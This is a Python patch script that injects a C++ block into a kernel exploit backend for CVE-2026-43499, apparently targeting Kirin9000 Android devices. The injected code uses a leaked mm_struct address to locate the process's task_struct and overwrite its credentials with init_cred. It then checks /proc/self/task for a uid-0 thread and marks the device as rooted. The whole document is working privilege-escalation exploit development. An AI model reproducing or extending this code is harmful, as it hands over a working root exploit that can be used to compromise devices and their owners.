#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""GLK_L5_MM: derive our own task_struct from KernelSnitch's mm_struct leak.

  task = (u64)*(mm + 0x330)          # mm->owner (offset seen in
                                     # mm_update_next_owner: ldr x8,[x0,#0x330])
  *(task + 0x800) = init_cred alias  # one write
  verify: sweep /proc/self/task/*/status for uid 0 (free)

Reads both halves (2 writes) so the address is exact -- no high-half guessing --
then one cred write; the verification costs nothing.
"""
import io

P = r'E:\Kirin9000-43499\ghostlock-app\src\core\session\backend\cve_2026_43499_backend.cpp'
s = io.open(P, encoding='utf-8').read()

ANCHOR = '            uintptr_t l5_store_target ='
assert ANCHOR in s

BLOCK = '''            /* mm->owner route: KernelSnitch's mm leak is reliable, so one
             * 8-byte read gives this process's task_struct exactly. */
            if (std::getenv("GLK_L5_MM") != nullptr && !l5_oracle) {
                const uintptr_t mm = session.heap.current.last_mm_struct;
                pr_info("L5 mm: leaked mm=0x%016zx\\n", static_cast<size_t>(mm));
                if (mm != 0) {
                    const uint32_t lo = kread32(mm + 0x330);
                    const uint32_t hi = kread32(mm + 0x334);
                    uintptr_t task = (static_cast<uintptr_t>(hi) << 32) | lo;
                    pr_info("L5 mm: owner lo=0x%08x hi=0x%08x task=0x%016zx\\n",
                            lo, hi, static_cast<size_t>(task));
                    if ((task >> 40) == 0xffffffULL && lo != 0xffffffffU) {
                        const bool ok = l5_write(
                            task + ghostlock::profile::task_cred_off(),
                            session.addresses.data_alias(
                                session.addresses.init_cred_image_addr()),
                            "L5 mm: cred=init_cred");
                        long rooted_tid = -1;
                        if (ok) {
                            DIR *td = opendir("/proc/self/task");
                            if (td != nullptr) {
                                struct dirent *de = nullptr;
                                while ((de = readdir(td)) != nullptr) {
                                    if (de->d_name[0] < '0' || de->d_name[0] > '9') continue;
                                    char tp[64];
                                    (void) snprintf(tp, sizeof(tp),
                                                    "/proc/self/task/%s/status",
                                                    de->d_name);
                                    char tb[512] = {0};
                                    const int tf = open(tp, O_RDONLY | O_CLOEXEC);
                                    if (tf < 0) continue;
                                    const ssize_t tg = read(tf, tb, sizeof(tb) - 1);
                                    close(tf);
                                    if (tg <= 0) continue;
                                    const char *tu = strstr(tb, "\\nUid:");
                                    if (tu == nullptr) continue;
                                    const long uu = strtol(tu + 5, nullptr, 10);
                                    pr_info("L5 mm: tid=%s uid=%ld\\n", de->d_name, uu);
                                    if (uu == 0) rooted_tid = strtol(de->d_name, nullptr, 10);
                                }
                                closedir(td);
                            }
                        }
                        if (rooted_tid > 0) {
                            pr_success("L5 mm: THREAD %ld IS uid 0 AND ALIVE\\n",
                                       rooted_tid);
                            chain.ever_rooted = 1;
                            return VictimRound::Rooted;
                        }
                    }
                }
            }

'''
s = s.replace(ANCHOR, BLOCK + ANCHOR, 1)
io.open(P, 'w', encoding='utf-8', newline='\n').write(s)
print('GLK_L5_MM added')
